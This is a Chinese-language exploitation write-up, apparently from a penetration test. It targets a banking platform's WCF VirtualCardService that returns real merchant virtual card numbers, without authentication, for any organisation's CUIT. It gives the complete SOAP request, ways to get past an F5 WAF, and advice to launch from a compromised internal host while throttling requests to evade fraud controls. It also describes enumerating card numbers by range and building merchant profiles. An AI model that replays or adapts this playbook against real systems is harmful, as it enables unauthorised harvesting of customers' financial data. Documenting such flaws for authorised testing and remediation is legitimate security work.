# HBE / ICBanking WCF VirtualCardService.svc：GetVirtualCard 匿名按 CUIT 返回真实商户虚拟卡号

## 0. 一句话结论
生产 WCF 服务 `VirtualCardService.svc` 的 `GetVirtualCard` **无任何认证**：从内网侧匿名 POST 标准 SOAP 1.1 请求，即可按任意组织 CUIT 取回**真实、确定性**的虚拟卡号 `NumberVC`（同一 CUIT 重放结果完全一致；不同组织结果不同但同前缀、序号递增）。对不存在的 CUIT 则透传下游 PagoMisCuentas 业务错误且 `NumberVC` 为空 —— 这正好构成阴性对照，证明字段来自真实数据而非随机生成。响应中 `Password` 恒为 nil，未同时泄露卡密码。

## 1. 前置
- 能**从内网侧**访问目标主机端口（本例 `9082`，非标准端口；平台直连不通时不要判死，改在已控内网 Windows 主机上用 PowerShell `HttpWebRequest`/`WebClient` 或 `Invoke-WebRequest` 发起）。
- 目标为 ASP.NET/WCF 站点：根路径目录浏览可泄露 `*.svc` / `*.asmx` 清单与 `Web.config`（非法下载 `.config` 会被 IIS 404 拦住，但文件名与目录结构可见）。
- **无需任何认证**：无 Cookie、无 Authorization、无客户端证书。
- 必须使用**标准 SOAP 1.1 形态**：`Content-Type: text/xml; charset=utf-8` + `SOAPAction` 头。前置的 F5 BIG-IP ASM 只对异常 SOAP 形态签名拦截，标准形态可穿透。
- 若被 F5 ASM 拦截（固定长度 HTML 拦截页、无源站头），先做 1.1→1.2 对照：`Content-Type: application/soap+xml` 且不带 `SOAPAction`（同主机 `*.asmx` 上该手法已验证可穿透 ASP.NET 业务层）。

## 2. 复现（4 步）

### ① 操作清单（可选但推荐）
```
GET /VirtualCardService.svc            # 200 → WSDL / 帮助页
GET /VirtualCardService.svc?wsdl       # 列方法
```
同主机常见的匿名业务方法：`GetVirtualCard`、`GetTrxList`（同族 `PermissionAndSignatures.asmx` 上还有 `queryOrganizationsAccounts` / `GetAccounts`）。

### ② 负对照：不存在的 CUIT
```
POST /VirtualCardService.svc HTTP/1.1
Host: <HBE_HOST>:9082
Content-Type: text/xml; charset=utf-8
SOAPAction: "http://tempuri.org/IVirtualCardService/GetVirtualCard"

<?xml version="1.0" encoding="utf-8"?>
<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/">
  <s:Body>
    <GetVirtualCard xmlns="http://tempuri.org/">
      <request xmlns:a="http://schemas.datacontract.org/2004/07/Infocorp.ICBanking.Common.Classes">
        <a:Cuit>30999999999</a:Cuit>
        <a:NDoc>20111111112</a:NDoc>
        <a:Name>ZZQ CTL</a:Name>
        <a:Pais>AR</a:Pais>
        <a:TDoc>96</a:TDoc>
      </request>
    </GetVirtualCard>
  </s:Body>
</s:Envelope>
```
```xml
HTTP 200
<a:ErrorList><a:ResponseWseError>
  <a:ErrorCode>ERR</a:ErrorCode>
  <a:ErrorMessage>BE1-30 … no se puede efectuar la transacción seleccionada … PagoMisCuentas …(Código 30)</a:ErrorMessage>
  <a:IdError>46108023</a:IdError>
  <a:Password i:nil="true"/>
</a:ResponseWseError></a:ErrorList>
<a:NumberVC i:nil="true"/>
```
→ 请求确实走到了真实下游 PagoMisCuentas，且不存在 CUIT 不给卡号。

### ③ 正向：真实组织 CUIT（一次命中即成立）
只替换 `<a:Cuit>` 与 `<a:Name>`：
```xml
HTTP 200
<a:ErrorList/>
<a:NumberVC>5892440027111135xx</a:NumberVC>   <!-- 真实卡号，此处后段脱敏 -->
<a:Warning/>
```
`Password` 为 `i:nil="true"`（卡密码未泄露）。`ErrorList` 为空表示下游成功。

### ④ 确定性与分配规律
- **原样重放同一 CUIT/NDoc/Name** → `NumberVC` 与上次**完全一致** → 不是随机生成。
- 换第二个真实组织 CUIT → 另一枚 `NumberVC`，**同前缀 `5892440027`、后段序号递增** → 卡号按组织顺序分配，存在按号段枚举其它商户虚拟卡号的嫌疑。
- 旁证组织真实性（同主机其它方法）：`GetTrxList` 传 CUIT+CUIL 为同一真实值时只报 `INA/3「Usuario inexistente en HBE.」`（CUIT 侧校验通过），传不存在的 CUIT 则报 `INE/5「Organización inexistente en HBE.」`。

## 3. 判据（必须同时成立）
| # | 观测 | 结论 |
|---|---|---|
| 1 | 真实 CUIT → `NumberVC` 非空、`ErrorList` 为空、`Password` nil | 匿名取得了真实卡号 |
| 2 | 同参数重放 → 同一 `NumberVC` | 确定性、来自真实绑定，非随机生成 |
| 3 | 不存在 CUIT → `BE1-30`/`IdError` + `NumberVC` nil | 阴性对照成立，排除"任意输入都出货" |
| 4 | 第二个真实组织 → 不同 `NumberVC`、同前缀、序号递增 | 按组织真实分配，存在号段枚举面 |

**证伪条件**：若对真实 CUIT 返回空/恒定错误码，或对不存在 CUIT 也返回同一 `NumberVC`，则"按 CUIT 泄露真实卡号"不成立。实测两点均相反。

## 4. 影响
- 未授权者可在内网侧按 CUIT **批量**拿到真实商户收款虚拟卡标识（确定性、可按号段枚举）。
- 与同主机服务族的其它匿名方法（`PermissionAndSignatures.queryOrganizationsAccounts` / `GetAccounts`、`GetTrxList` 的存在性 oracle）拼接，可形成 **商户账户 + 虚拟卡号** 画像；同一族 `VirtualCardService` 还有其它方法可继续枚举。
- 未拿到卡密码（`Password` 恒 nil），因此本条是**信息泄露/未授权读取**，不是直接盗刷。

## 5. 失败时常见原因
| 现象 | 原因 / 处置 |
|---|---|
| 返回固定长度 HTML 拦截页（无源站头） | F5 ASM 按 SOAP 形态拦截：确保是标准 1.1（`text/xml` + `SOAPAction`），或改 SOAP 1.2（`application/soap+xml`、无 `SOAPAction`） |
| 404 | 服务名/大小写不符：先看根目录目录浏览里的 `*.svc` 清单，或用 `?wsdl` |
| `NumberVC` 恒空但无错误 | CUIT 不存在或无虚拟卡绑定：换一个已知真实组织 CUIT |
| 连接超时 / 拒绝 | 平台出口不通该内网段：必须在已控内网主机上发起（本例经命令通道用 PowerShell 发） |
| 400 / 反序列化错误 | 命名空间写错：`request` 必须带 `xmlns:a="http://schemas.datacontract.org/2004/07/Infocorp.ICBanking.Common.Classes"`，字段为 `Cuit/NDoc/Name/Pais/TDoc` |
| 请求频率触发风控 | 间隔 ≥1.8s 串行发送（本例即如此） |

## 6. 边界与合规
- 只做只读查询，不写数据；未获取卡密码。
- 卡号/组织名在本条中已脱敏；批量枚举前先确认委托授权范围，避免触碰真实客户数据。
- 同主机关联手法见：IIS 目录浏览泄露服务清单、ASMX `SOAPAction`/`Content-Type` 绕过 F5 ASM 后匿名调业务方法。